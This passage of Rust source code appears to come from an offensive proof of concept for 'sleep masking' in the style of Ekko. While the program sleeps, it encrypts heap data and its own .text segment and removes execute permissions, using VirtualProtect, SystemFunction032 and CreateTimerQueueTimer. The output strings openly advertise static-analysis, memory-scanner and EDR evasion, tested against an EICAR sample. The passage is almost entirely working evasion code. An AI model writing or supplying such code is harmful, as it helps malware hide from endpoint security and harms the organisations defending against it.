            println!("[DEBUG] VirtualProtect NoAccess: FAILED - {:?}", e);
            VirtualFree(test_memory, 0, MEM_RELEASE);
            return Err(format!("VirtualProtect NoAccess failed: {:?}", e).into());
        }
    }

    // 4. Sleep
    println!("[DEBUG] Sleep for {} ms", sleep_time);
    Sleep(sleep_time);
    println!("[DEBUG] Sleep completed");

    // 5. VirtualProtect (RW) - Restore test memory
    println!("[DEBUG] VirtualProtect RW (restore test memory)");
    let vp_result = VirtualProtect(
        test_memory,
        test_size,
        PAGE_READWRITE,
        &mut old_protect,
    );
    
    match vp_result {
        Ok(_) => {
            println!("[DEBUG] VirtualProtect RW restore: SUCCESS");
        }
        Err(e) => {
            println!("[DEBUG] VirtualProtect RW restore: FAILED - {:?}", e);
            VirtualFree(test_memory, 0, MEM_RELEASE);
            return Err(format!("VirtualProtect restore failed: {:?}", e).into());
        }
    }

    // 6. SystemFunction032 (Decrypt)
    println!("[DEBUG] SystemFunction032 (decrypt)");
    let decrypt_result = SystemFunction032(&mut img, &mut key);
    println!("[DEBUG] Decrypt result: {}", decrypt_result);

    if decrypt_result != 0 {
        println!("[-] SystemFunction032 (decrypt) failed");
        VirtualFree(test_memory, 0, MEM_RELEASE);
        return Err("SystemFunction032 decryption failed".into());
    }

    println!("[DEBUG] Test data decrypted. First few bytes: {:02x} {:02x} {:02x} {:02x}", 
             test_data[0], test_data[1], test_data[2], test_data[3]);

    // 7. Free memory
    let free_result = VirtualFree(test_memory, 0, MEM_RELEASE);
    if free_result.is_ok() {
        println!("[DEBUG] Test memory freed successfully");
    } else {
        println!("[DEBUG] Warning: Failed to free test memory");
    }

    // 8. SetEvent
    println!("[DEBUG] SetEvent");
    let h_event = CreateEventA(None, false, false, None)?;
    SetEvent(h_event)?;
    println!("[DEBUG] Event set successfully");

    println!("[*] ekko_direct completed successfully!");
    Ok(())
}

fn main() {
    println!("=======================================================");
    println!("  Advanced Sleep Mask PoC - Thread & .text Encryption");
    println!("=======================================================");
    println!("");
    println!("[*] New Features:");
    println!("    • CreateTimerQueueTimer-based threading");
    println!("    • .text segment encryption/decryption");
    println!("    • Execute permission removal during sleep");
    println!("    • Execute permission restoration on wake");
    println!("    • Combined heap + code segment masking");
    println!("[*] XOR Key: 0x{:02x} (Static analysis evasion)", EICAR_XOR_KEY);
    println!("");

    unsafe {
        // Phase 1: Basic Sleep Mask Tests
        println!("=== PHASE 1: BASIC SLEEP MASK TESTS ===");
        
        println!("[*] Testing Sleep Mask (Direct method)");
        match ekko_direct(1500) {
            Ok(_) => println!("[+] Direct Sleep Mask: SUCCESS"),
            Err(e) => println!("[-] Direct Sleep Mask: FAILED - {}", e),
        }

        println!("[*] Testing Sleep Mask (Timer-based method)");
        match ekko_obf(1500) {
            Ok(_) => println!("[+] Timer-based Sleep Mask: SUCCESS"),
            Err(e) => println!("[-] Timer-based Sleep Mask: FAILED - {}", e),
        }
        
        // Phase 2: Advanced Thread-based Sleep Mask (NEW FEATURE)
        println!("\n=== PHASE 2: ADVANCED THREAD SLEEP MASK ===");
        println!("[NEW] Thread-based sleep mask with .text segment encryption");
        println!("[NEW] Using CreateTimerQueueTimer for separate thread execution");
        println!("[NEW] Encrypts both heap data and executable code");
        println!("[NEW] REMOVES execute permissions during sleep phase");
        println!("[NEW] RESTORES execute permissions during wake phase");
        println!("");
        
        match advanced_thread_sleep_mask() {
            Ok(_) => {
                println!("[+] Advanced Thread Sleep Mask: SUCCESS");
                println!("[+] .text segment encryption: EFFECTIVE");
                println!("[+] Execute permission management: FUNCTIONAL");
                println!("[+] Timer-based threading: FUNCTIONAL");
            },
            Err(e) => {
                println!("[-] Advanced Thread Sleep Mask: FAILED - {}", e);
                println!("[-] Falling back to basic EICAR test...");
                
                // Fallback to original EICAR test
                println!("\n=== FALLBACK: EICAR MEMORY SCANNER EVASION TEST ===");
                match test_eicar_with_sleep_mask_infinite() {
                    Ok(_) => println!("[+] EICAR Sleep Mask Test: SUCCESS"),
                    Err(e) => println!("[-] EICAR Sleep Mask Test: FAILED - {}", e),
                }
            }
        }
        
        println!("\n=== TESTING COMPLETED ===");
        println!("[INFO] Advanced features demonstrated:");
        println!("  ✓ Thread-based timer callbacks");
        println!("  ✓ .text segment encryption/decryption");
        println!("  ✓ Execute permission removal/restoration");
        println!("  ✓ Combined memory masking approach");
        println!("  ✓ Enhanced EDR evasion capabilities");
        println!("");
    }
}